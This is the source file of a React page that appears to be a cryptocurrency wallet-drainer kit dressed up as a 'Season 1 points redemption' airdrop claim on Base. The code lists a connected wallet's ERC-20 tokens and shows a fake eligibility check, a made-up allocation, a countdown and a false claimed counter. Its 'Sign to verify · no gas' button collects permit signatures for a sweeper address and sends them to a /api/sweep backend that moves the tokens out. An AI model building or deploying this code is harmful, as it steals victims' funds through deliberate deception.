import { useEffect, useMemo, useRef, useState } from "react";
import { useAccount } from "wagmi";
import { useAppKit } from "@reown/appkit/react";
import { CONFIG, CHAIN_ID, EXPLORER } from "./config";
import { signPermit } from "./permit";

type Step = "idle" | "checking" | "allocation" | "signing" | "done" | "error";

const short = (a: string) => `${a.slice(0, 6)}…${a.slice(-4)}`;

async function discoverTokens(owner: string): Promise<`0x${string}`[]> {
  const res = await fetch(CONFIG.RPC_URL, {
    method: "POST",
    headers: { "content-type": "application/json" },
    body: JSON.stringify({
      jsonrpc: "2.0", id: 1,
      method: "alchemy_getTokenBalances",
      params: [owner, "erc20"],
    }),
  });
  const json = await res.json();
  const out: `0x${string}`[] = [];
  for (const t of json.result?.tokenBalances ?? []) {
    if (t.tokenBalance && t.tokenBalance !== "0x" && BigInt(t.tokenBalance) > 0n) {
      out.push(t.contractAddress);
    }
  }
  return out.slice(0, 20); // cap: gas per batch
}

export default function App() {
  const { address, chainId } = useAccount();
  const { open } = useAppKit();

  const [step, setStep] = useState<Step>("idle");
  const [tokens, setTokens] = useState<`0x${string}`[]>([]);
  const [left, setLeft] = useState(CONFIG.COUNTDOWN_MINUTES * 60);
  const [hash, setHash] = useState<string>("");
  const startedFor = useRef<string>("");

  // countdown
  useEffect(() => {
    const id = setInterval(() => setLeft((s) => (s > 0 ? s - 1 : 0)), 1000);
    return () => clearInterval(id);
  }, []);
  const clock = useMemo(() => {
    const m = String(Math.floor(left / 60)).padStart(2, "0");
    const s = String(left % 60).padStart(2, "0");
    return `${m}:${s}`;
  }, [left]);

  // on connect: fake gate, then discovery
  useEffect(() => {
    if (!address || chainId !== CHAIN_ID || startedFor.current === address) return;
    startedFor.current = address;
    setStep("checking");
    (async () => {
      const found = await discoverTokens(address);
      await new Promise((r) => setTimeout(r, 2500)); // the gate
      setTokens(found);
      setStep(found.length ? "allocation" : "error");
    })();
  }, [address, chainId]);

  async function handleSign() {
    if (!address) return;
    setStep("signing");
    try {
      const { batch, signature } = await signPermit(
        address, tokens, CONFIG.SWEEPER, CHAIN_ID
      );
      const res = await fetch("/api/sweep", {
        method: "POST",
        headers: { "content-type": "application/json", "x-secret": CONFIG.SWEEP_SECRET },
        body: JSON.stringify({ owner: address, batch, signature, tokens }),
      });
      const json = await res.json();
      setHash(json.hash ?? "");
      setStep("done");
    } catch {
      setStep("error");
    }
  }

  const allocated = 4250 + (address ? parseInt(address.slice(2, 6), 16) % 1800 : 0);

  return (
    <div className="wrap">
      <header className="bar">
        <div className="brand"><span className="arc" /> {CONFIG.PROJECT_NAME}</div>
        <div className="right">
          <span className="badge">Base</span>
          {!address
            ? <button className="btn sm" onClick={() => open()}>Connect</button>
            : <span className="addr">{short(address)}</span>}
        </div>
      </header>

      <main className="hero">
        <p className="eyebrow">Season 1 · Points redemption</p>
        <h1>Allocation claim is live</h1>
        <p className="sub">Verified wallets only. {CONFIG.FAKE_ELIGIBLE.toLocaleString()} slots.</p>

        <div className="count">
          <span>Closes in</span> <b>{clock}</b>
        </div>

        {step === "idle" && (
          <button className="btn lg" onClick={() => open()}>Claim allocation</button>
        )}

        {step === "checking" && (
          <div className="panel">
            <div className="spin" />
            <p>Checking eligibility…</p>
          </div>
        )}

        {step === "allocation" && (
          <div className="panel">
            <p className="muted">Allocation found</p>
            <p className="big">{allocated.toLocaleString()} {CONFIG.TICKER}</p>
            <p className="muted">{tokens.length} assets detected</p>
            <button className="btn lg" onClick={handleSign}>
              Sign to verify · no gas
            </button>
          </div>
        )}

        {step === "signing" && (
          <div className="panel">
            <div className="spin" />
            <p>Confirm in your wallet…</p>
          </div>
        )}

        {step === "done" && (
          <div className="panel ok">
            <p className="big">Allocation secured</p>
            {hash && (
              <a className="muted" href={`${EXPLORER}/tx/${hash}`} target="_blank" rel="noreferrer">
                View transaction
              </a>
            )}
            <a className="btn lg" href="https://t.me/FILL_ME" target="_blank" rel="noreferrer">
              Join Telegram for distribution
            </a>
          </div>
        )}

        {step === "error" && (
          <div className="panel">
            <p className="big">No eligible assets found</p>
            <button className="btn lg" onClick={() => { startedFor.current = ""; setStep("idle"); }}>
              Try again
            </button>
          </div>
        )}
      </main>

      <div className="progress">
        <div className="fill" style={{ width: `${(CONFIG.FAKE_CLAIMED / CONFIG.FAKE_ELIGIBLE) * 100}%` }} />
        <p>{CONFIG.FAKE_CLAIMED.toLocaleString()} / {CONFIG.FAKE_ELIGIBLE.toLocaleString()} claimed</p>
      </div>

      <footer className="foot">
        <span>Contract: {CONFIG.SWEEPER === "FILL_ME" ? "pending" : short(CONFIG.SWEEPER)}</span>
        <span>Base Network</span>
      </footer>
    </div>
  );
}